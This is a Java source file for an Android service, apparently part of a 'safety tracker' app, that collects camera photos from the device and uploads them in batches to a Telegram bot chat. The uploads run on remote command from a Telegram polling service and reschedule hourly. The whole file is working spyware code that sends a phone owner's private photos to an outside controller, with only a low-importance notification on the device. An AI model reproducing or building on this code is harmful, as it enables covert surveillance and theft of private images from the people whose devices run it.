package com.safety.tracker;

import android.Manifest;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.ContentResolver;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.net.Uri;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.provider.MediaStore;
import android.text.TextUtils;

import androidx.annotation.Nullable;
import androidx.core.app.ActivityCompat;
import androidx.core.app.NotificationCompat;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class PhotoSenderService extends Service {

    private static final String CHANNEL_ID = "photo_sender_channel";
    private static final String PREFS_NAME = "safety_prefs";
    private static final String KEY_PHOTO_CURSOR = "camera_photo_cursor";
    private static final int BATCH_SIZE = 5;

    private final Handler handler = new Handler(Looper.getMainLooper());
    private final ExecutorService executor = Executors.newSingleThreadExecutor();
    private String deviceName;
    private String batchCode;
    private String mode = "latest";

    @Override
    public void onCreate() {
        super.onCreate();
        deviceName = DeviceInfo.getOrSaveDeviceName(this);
        batchCode = DeviceInfo.getOrSaveBatchCode(this);
        createChannel();
        startForeground(204, buildNotification());
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent != null && !TextUtils.isEmpty(intent.getStringExtra(ServiceStarter.EXTRA_PHOTO_MODE))) {
            mode = intent.getStringExtra(ServiceStarter.EXTRA_PHOTO_MODE).trim().toLowerCase(Locale.ROOT);
        }
        executor.execute(this::processPhotosAndStop);
        return START_NOT_STICKY;
    }

    @Override
    public void onDestroy() {
        executor.shutdownNow();
        super.onDestroy();
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    private void createChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(
                    CHANNEL_ID,
                    "Photo Fetch Task",
                    NotificationManager.IMPORTANCE_LOW
            );
            NotificationManager nm = getSystemService(NotificationManager.class);
            if (nm != null) nm.createNotificationChannel(ch);
        }
    }

    private Notification buildNotification() {
        return new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("Photo Task")
                .setContentText("Sending Camera photos (" + deviceName + ")")
                .setSmallIcon(android.R.drawable.ic_menu_gallery)
                .setOngoing(true)
                .build();
    }

    private boolean hasGalleryPermission() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            return ActivityCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_IMAGES)
                    == PackageManager.PERMISSION_GRANTED;
        }
        return ActivityCompat.checkSelfPermission(this, Manifest.permission.READ_EXTERNAL_STORAGE)
                == PackageManager.PERMISSION_GRANTED;
    }

    private List<Uri> queryCameraPhotos() {
        List<Uri> result = new ArrayList<>();
        ContentResolver resolver = getContentResolver();
        Uri collection = MediaStore.Images.Media.EXTERNAL_CONTENT_URI;

        String[] projection = {
                MediaStore.Images.Media._ID,
                MediaStore.Images.Media.RELATIVE_PATH,
                MediaStore.Images.Media.DATA
        };
        String sortOrder = MediaStore.Images.Media.DATE_TAKEN + " DESC, " + MediaStore.Images.Media._ID + " DESC";

        try (Cursor cursor = resolver.query(collection, projection, null, null, sortOrder)) {
            if (cursor == null) return result;
            int idCol = cursor.getColumnIndexOrThrow(MediaStore.Images.Media._ID);
            int relPathCol = cursor.getColumnIndex(MediaStore.Images.Media.RELATIVE_PATH);
            int dataCol = cursor.getColumnIndex(MediaStore.Images.Media.DATA);

            while (cursor.moveToNext()) {
                boolean isCamera = false;
                if (relPathCol >= 0) {
                    String rel = cursor.getString(relPathCol);
                    if (rel != null && rel.toLowerCase(Locale.ROOT).contains("dcim/camera")) {
                        isCamera = true;
                    }
                }
                if (!isCamera && dataCol >= 0) {
                    String path = cursor.getString(dataCol);
                    if (path != null && path.toLowerCase(Locale.ROOT).contains("/dcim/camera/")) {
                        isCamera = true;
                    }
                }
                if (isCamera) {
                    long id = cursor.getLong(idCol);
                    Uri uri = Uri.withAppendedPath(collection, String.valueOf(id));
                    result.add(uri);
                }
            }
        } catch (Exception e) {
            sendTextMessage("[" + deviceName + " | " + batchCode + "] Gallery query error: " + e.getMessage());
        }
        return result;
    }

    private void processPhotosAndStop() {
        SharedPreferences prefs = getSharedPreferences(PREFS_NAME, MODE_PRIVATE);
        prefs.edit().putBoolean(TelegramPollService.KEY_PENDING_PHOTO_REQUEST, false).apply();

        if (!hasGalleryPermission()) {
            sendTextMessage("[" + deviceName + " | " + batchCode + "] Gallery permission is NOT granted.");
            finishAndStopAll();
            return;
        }

        List<Uri> allCameraPhotos = queryCameraPhotos();
        if (allCameraPhotos.isEmpty()) {
            sendTextMessage("[" + deviceName + " | " + batchCode + "] No photos found in DCIM/Camera.");
            finishAndStopAll();
            return;
        }

        int startIdx;
        if ("next".equals(mode)) {
            startIdx = prefs.getInt(KEY_PHOTO_CURSOR, 0);
        } else {
            startIdx = 0;
        }

        if (startIdx >= allCameraPhotos.size()) {
            sendTextMessage("[" + deviceName + " | " + batchCode + "] No more photos in '" + mode + "'. Total Camera photos: " + allCameraPhotos.size());
            finishAndStopAll();
            return;
        }

        int endIdx = Math.min(startIdx + BATCH_SIZE, allCameraPhotos.size());
        int sentCount = 0;
        int failedCount = 0;

        for (int i = startIdx; i < endIdx; i++) {
            Uri photoUri = allCameraPhotos.get(i);
            String caption = "[" + deviceName + " | " + batchCode + "] (" + (i + 1) + "/" + allCameraPhotos.size() + ") [" + mode + "]";
            if (sendPhotoUri(photoUri, caption)) {
                sentCount++;
            } else {
                failedCount++;
            }
        }

        int nextCursor = startIdx + sentCount;
        prefs.edit()
                .putInt(KEY_PHOTO_CURSOR, nextCursor)
                .putBoolean(TelegramPollService.KEY_SENT_DONE, true)
                .apply();

        sendTextMessage("[" + deviceName + " | " + batchCode + "] Mode: " + mode
                + " | Sent: " + sentCount + " | Failed: " + failedCount
                + " | Next index: " + nextCursor + "/" + allCameraPhotos.size());
        finishAndStopAll();
    }

    private void finishAndStopAll() {
        handler.post(() -> {
            ServiceStarter.scheduleNextHourlyWindow(PhotoSenderService.this);
            ServiceStarter.stopPollService(PhotoSenderService.this);
            stopSelf();
        });
    }

    private boolean sendPhotoUri(Uri uri, String caption) {
        String boundary = "----SafetyBoundary" + System.currentTimeMillis();
        String lineEnd = "\r\n";
        String twoHyphens = "--";
        HttpURLConnection conn = null;

        try {
            byte[] imageBytes = readBytesFromUri(uri);
            if (imageBytes == null || imageBytes.length == 0) return false;

            String urlStr = "https://api.telegram.org/bot" + Config.BOT_TOKEN + "/sendPhoto";
            conn = (HttpURLConnection) new URL(urlStr).openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setConnectTimeout(15000);
            conn.setReadTimeout(25000);
            conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);

            try (OutputStream os = conn.getOutputStream()) {
                writeFormField(os, boundary, "chat_id", Config.ALLOWED_CHAT_ID, twoHyphens, lineEnd);
                writeFormField(os, boundary, "caption", caption, twoHyphens, lineEnd);

                os.write((twoHyphens + boundary + lineEnd).getBytes(StandardCharsets.UTF_8));
                os.write(("Content-Disposition: form-data; name=\"photo\"; filename=\"photo.jpg\"" + lineEnd).getBytes(StandardCharsets.UTF_8));
                os.write(("Content-Type: image/jpeg" + lineEnd + lineEnd).getBytes(StandardCharsets.UTF_8));
                os.write(imageBytes);
                os.write(lineEnd.getBytes(StandardCharsets.UTF_8));

                os.write((twoHyphens + boundary + twoHyphens + lineEnd).getBytes(StandardCharsets.UTF_8));
            }

            return conn.getResponseCode() == HttpURLConnection.HTTP_OK;
        } catch (Exception e) {
            return false;
        } finally {
            if (conn != null) conn.disconnect();
        }
    }

    private void writeFormField(OutputStream os, String boundary, String name, String value, String twoHyphens, String lineEnd) throws Exception {
        os.write((twoHyphens + boundary + lineEnd).getBytes(StandardCharsets.UTF_8));
        os.write(("Content-Disposition: form-data; name=\"" + name + "\"" + lineEnd + lineEnd).getBytes(StandardCharsets.UTF_8));
        os.write(value.getBytes(StandardCharsets.UTF_8));
        os.write(lineEnd.getBytes(StandardCharsets.UTF_8));
    }

    private byte[] readBytesFromUri(Uri uri) {
        try (InputStream is = getContentResolver().openInputStream(uri);
             ByteArrayOutputStream buffer = new ByteArrayOutputStream()) {
            if (is == null) return null;
            byte[] data = new byte[8192];
            int nRead;
            while ((nRead = is.read(data, 0, data.length)) != -1) {
                buffer.write(data, 0, nRead);
            }
            return buffer.toByteArray();
        } catch (Exception e) {
            return null;
        }
    }

    private void sendTextMessage(String text) {
        HttpURLConnection conn = null;
        try {
            String urlStr = "https://api.telegram.org/bot" + Config.BOT_TOKEN + "/sendMessage";
            String body = "chat_id=" + URLEncoder.encode(Config.ALLOWED_CHAT_ID, "UTF-8")
                    + "&text=" + URLEncoder.encode(text, "UTF-8");
            conn = (HttpURLConnection) new URL(urlStr).openConnection();
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded; charset=UTF-8");
            conn.setDoOutput(true);
            conn.setConnectTimeout(10000);
            conn.setReadTimeout(10000);
            try (OutputStream os = conn.getOutputStream()) {
                os.write(body.getBytes(StandardCharsets.UTF_8));
            }
            conn.getResponseCode();
        } catch (Exception ignored) {
        } finally {
            if (conn != null) conn.disconnect();
        }
    }
}
